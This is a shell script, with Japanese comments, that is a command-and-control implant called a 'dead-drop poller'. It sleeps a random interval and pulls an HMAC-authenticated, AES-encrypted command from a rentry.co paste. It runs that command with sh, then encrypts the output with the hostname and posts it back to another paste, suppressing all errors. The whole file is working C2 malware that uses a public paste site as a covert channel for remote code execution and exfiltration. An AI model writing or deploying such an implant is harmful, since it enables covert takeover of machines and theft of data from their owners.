#!/bin/sh
# rentry デッドドロップ・ポーラ v1。1 実行 = 1 周期。設定は同ディレクトリの c2.env。
# 状態: seq（実行済みの最大番号）。結果は結果ページへ upsert。
# 出力: 標準エラーなし。常に exit 0。
umask 077

D=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd) || exit 0
[ -f "$D/c2.env" ] || exit 0
_E_INT=${INT:-}; _E_JIT=${JITTER:-}; _E_BASE=${BASE_URL:-}; _E_CAP=${CAPTCHA_CODE:-}
. "$D/c2.env"

BASE_URL=${_E_BASE:-${BASE_URL:-https://rentry.co}}
INT=${_E_INT:-${INT:-5400}}
JIT=${_E_JIT:-${JITTER:-5400}}
CAPTCHA_CODE=${_E_CAP:-${CAPTCHA_CODE:-}}
S=$D/seq
SEQ=$(cat "$S" 2>/dev/null)
SEQ=$(printf '%s' "${SEQ:-0}" | sed 's/^0*//')
[ -n "$SEQ" ] || SEQ=0

J=$(od -An -N2 -tu2 /dev/urandom | tr -d ' \n')
sleep $((INT + J % JIT))

api() {
  p=$1; shift
  case "$BASE_URL" in
    http://127.0.0.1*|http://localhost*) set -- --noproxy '*' "$@" ;;
  esac
  curl -sS -X POST "$@" "$BASE_URL/api/$p"
}

fetch() { # slug code [captcha]
  if [ -n "${CAPTCHA_CODE:-}" ]; then
    api "fetch/$1" -d "edit_code=$2" -d "captcha_code=$CAPTCHA_CODE"
  else
    api "fetch/$1" -d "edit_code=$2"
  fi
}

post_result() { # text
  if [ -n "${CAPTCHA_CODE:-}" ]; then
    api "edit/$RESULT" --data-urlencode "edit_code=$RESULT_CODE" \
      --data-urlencode "update_mode=upsert" --data-urlencode "text=$1" \
      -d "captcha_code=$CAPTCHA_CODE"
  else
    api "edit/$RESULT" --data-urlencode "edit_code=$RESULT_CODE" \
      --data-urlencode "update_mode=upsert" --data-urlencode "text=$1"
  fi
}

R=$(fetch "$BOARD" "$BOARD_CODE")
[ -n "$R" ] || exit 0
R=$(printf '%s' "$R" | tr -d '\r\n')
printf '%s' "$R" | grep -Eq '"status": ?"200"' || exit 0

T=$(printf '%s' "$R" | sed -n 's/^.*"text": "\([^"]*\)".*$/\1/p' | head -n1)
T=$(printf '%s' "$T" | tr -d '\r' | sed 's/\\n*$//')
[ -n "$T" ] || exit 0

OIFS=$IFS; IFS='|'; set -- $T; IFS=$OIFS
N=${1:-}; M=${2:-}; B=${3:-}
case "$N" in ''|*[!0-9]*) exit 0 ;; esac
[ ${#N} -le 9 ] || exit 0
[ ${#M} -eq 64 ] || exit 0
[ -n "$B" ] || exit 0
case "$M" in *[!0-9a-f]*) exit 0 ;; esac

NN=$(printf '%s' "$N" | sed 's/^0*//')
[ -n "$NN" ] || NN=0
[ "$NN" -gt "$SEQ" ] || exit 0

MK=$(printf '%s' mac | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}')
[ "$(printf 'v1|%s|%s' "$N" "$B" | openssl dgst -sha256 -hmac "$MK" | awk '{print $NF}')" = "$M" ] || exit 0

K=$(printf 'c|k|%s' "$N" | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}')
V=$(printf 'c|i|%s' "$N" | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}' | cut -c1-32)
printf '%s' "$B" | openssl enc -d -base64 -A | openssl enc -d -aes-256-ctr -K "$K" -iv "$V" -nosalt > "$D/cmd.$$" 2>/dev/null || exit 0
[ -s "$D/cmd.$$" ] || exit 0

sh "$D/cmd.$$" > "$D/out.$$" 2>&1
RC=$?
OUT=$(tail -c 8000 "$D/out.$$")

{
  printf 'v1|%s|%s|%s\n' "$(hostname 2>/dev/null || uname -n)" "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$RC"
  printf '%s' "$OUT"
} > "$D/res.$$"

RB=$(openssl enc -base64 -A < "$D/res.$$")
RK=$(printf 'r|k|%s' "$N" | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}')
RV=$(printf 'r|i|%s' "$N" | openssl dgst -sha256 -hmac "$KEY" | awk '{print $NF}' | cut -c1-32)
RCT=$(printf '%s' "$RB" | openssl enc -d -base64 -A | openssl enc -aes-256-ctr -K "$RK" -iv "$RV" -nosalt | openssl enc -base64 -A)
RMAC=$(printf 'v1|%s|%s' "$N" "$RCT" | openssl dgst -sha256 -hmac "$MK" | awk '{print $NF}')

A=
i=0
while [ $i -lt 3 ]; do
  A=$(post_result "$N|$RMAC|$RCT")
  printf '%s' "$A" | grep -Eq '"status": ?"200"' && break
  i=$((i + 1))
  [ $i -lt 3 ] && sleep $((i * 20))
done

if printf '%s' "$A" | grep -Eq '"status": ?"200"'; then
  printf '%s\n' "$NN" > "$S"
fi

rm -f "$D"/cmd.$$ "$D"/out.$$ "$D"/res.$$
exit 0
